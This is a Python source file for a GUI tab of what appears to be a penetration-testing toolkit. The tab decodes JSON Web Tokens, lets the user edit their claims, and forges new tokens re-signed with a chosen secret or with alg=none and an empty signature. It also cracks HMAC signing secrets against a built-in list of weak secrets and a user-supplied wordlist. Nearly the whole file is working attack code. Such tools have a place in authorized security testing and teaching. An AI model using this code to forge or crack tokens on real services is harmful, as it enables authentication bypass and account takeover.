"""JWT tool: decode, tamper, forge (incl. alg=none) and crack HS secrets."""

import base64
import json
import hmac
import hashlib
from tkinter import ttk, filedialog, scrolledtext

from utils import BaseTab

BUILTIN_SECRETS = [
    "secret", "password", "123456", "changeme", "jwt", "jwtsecret", "key",
    "secretkey", "supersecret", "admin", "test", "dev", "your-256-bit-secret",
    "s3cr3t", "mysecret", "token", "qwerty",
]

DIGESTS = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}


def b64url_decode(s: str) -> bytes:
    s += "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s)


def b64url_encode(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def split_token(token: str) -> list[str]:
    parts = token.strip().split(".")
    if len(parts) < 2:
        raise ValueError("not a JWT")
    return parts


def decode_token(token: str):
    parts = split_token(token)
    header = json.loads(b64url_decode(parts[0]))
    payload = json.loads(b64url_decode(parts[1]))
    sig = parts[2] if len(parts) > 2 else ""
    return header, payload, sig


def sign(header: dict, payload: dict, secret: str, alg: str) -> str:
    header = dict(header)
    header["alg"] = alg
    h = b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    p = b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    msg = f"{h}.{p}".encode()
    if alg == "none":
        sig = ""
    else:
        sig = b64url_encode(hmac.new(secret.encode(), msg, DIGESTS[alg]).digest())
    return f"{h}.{p}.{sig}"


def crack(token: str, candidates: list[str]) -> str | None:
    parts = split_token(token)
    if len(parts) < 3:
        return None
    try:
        header = json.loads(b64url_decode(parts[0]))
    except Exception:
        return None
    alg = header.get("alg", "HS256")
    if alg not in DIGESTS:
        return None
    msg = f"{parts[0]}.{parts[1]}".encode()
    target = parts[2]
    for cand in candidates:
        sig = b64url_encode(hmac.new(cand.encode(), msg, DIGESTS[alg]).digest())
        if hmac.compare_digest(sig, target):
            return cand
    return None


class JwtTab(BaseTab):
    def __init__(self, parent):
        super().__init__(parent, "JWT Tool",
                         "Decode and tamper JSON Web Tokens, forge alg=none or "
                         "re-signed tokens, and crack weak HMAC (HS256/384/512) "
                         "secrets against a wordlist.")

        self.label("token")
        self.token = self.entry(56)
        self.button("Decode", self.do_decode)

        self.label("wordlist")
        self.wordlist = self.entry(26)
        self.button("Browse", self.pick_wordlist)
        self.button("Crack", self.do_crack)

        row2 = ttk.Frame(self)
        row2.pack(fill="x", pady=(0, 6), before=self.output)
        ttk.Label(row2, text="alg").pack(side="left", padx=(0, 4))
        self.alg = ttk.Combobox(row2, values=["none", "HS256", "HS384", "HS512"],
                                width=8, state="readonly")
        self.alg.set("HS256")
        self.alg.pack(side="left", padx=(0, 8))
        ttk.Label(row2, text="secret").pack(side="left", padx=(0, 4))
        self.secret = ttk.Entry(row2, width=26)
        self.secret.pack(side="left", padx=(0, 8))
        ttk.Button(row2, text="Forge", command=self.do_forge).pack(side="left", padx=(0, 6))
        ttk.Button(row2, text="Forge none", command=self.do_none).pack(side="left", padx=(0, 6))
        ttk.Button(row2, text="Copy", command=self.do_copy).pack(side="left")

        self.payload = scrolledtext.ScrolledText(self, wrap="word", height=7,
                                                 font=("monospace", 10))
        self.payload.pack(fill="x", pady=(0, 6), before=self.output)
        self.payload.insert("1.0", "{}")

        self.log("[jwt] paste a token, decode to load claims below, edit them, "
                 "then forge with a secret or alg=none.")

    def pick_wordlist(self):
        path = filedialog.askopenfilename(title="wordlist")
        if path:
            self.wordlist.delete(0, "end")
            self.wordlist.insert(0, path)

    def do_decode(self):
        try:
            header, payload, sig = decode_token(self.token.get())
        except Exception as e:
            self.log(f"[!] {e}")
            return
        self.payload.delete("1.0", "end")
        self.payload.insert("1.0", json.dumps(payload, indent=2))
        self.log(f"[header]  {json.dumps(header)}")
        self.log(f"[payload] {json.dumps(payload)}")
        self.log(f"[sig]     {sig or '(empty)'}")

    def _payload(self) -> dict:
        try:
            return json.loads(self.payload.get("1.0", "end").strip() or "{}")
        except json.JSONDecodeError as e:
            self.log(f"[!] payload json: {e}")
            return None

    def _header(self) -> dict:
        try:
            return decode_token(self.token.get())[0]
        except Exception:
            return {"typ": "JWT", "alg": "HS256"}

    def do_forge(self):
        payload = self._payload()
        if payload is None:
            return
        token = sign(self._header(), payload, self.secret.get(), self.alg.get())
        self.token.delete(0, "end")
        self.token.insert(0, token)
        self.log(f"[+] forged ({self.alg.get()}): {token}")

    def do_none(self):
        payload = self._payload()
        if payload is None:
            return
        token = sign(self._header(), payload, "", "none")
        self.token.delete(0, "end")
        self.token.insert(0, token)
        self.log(f"[+] alg=none token: {token}")

    def do_crack(self):
        token = self.token.get().strip()
        if not token:
            self.log("[!] paste a token first")
            return
        candidates = list(BUILTIN_SECRETS)
        path = self.wordlist.get().strip()
        if path:
            try:
                with open(path, errors="replace") as f:
                    candidates += [line.rstrip("\r\n") for line in f if line.strip()]
            except OSError as e:
                self.log(f"[!] {e}")
        self.log(f"[*] cracking against {len(candidates)} candidates")
        self.run_bg(self._crack, token, candidates)

    def _crack(self, token: str, candidates: list[str]):
        found = crack(token, candidates)
        if found:
            self.log(f"[+] SECRET FOUND: {found!r}")
        else:
            self.log("[-] no secret in the wordlist")

    def do_copy(self):
        self.clipboard_clear()
        self.clipboard_append(self.token.get())
        self.log("[+] token copied")
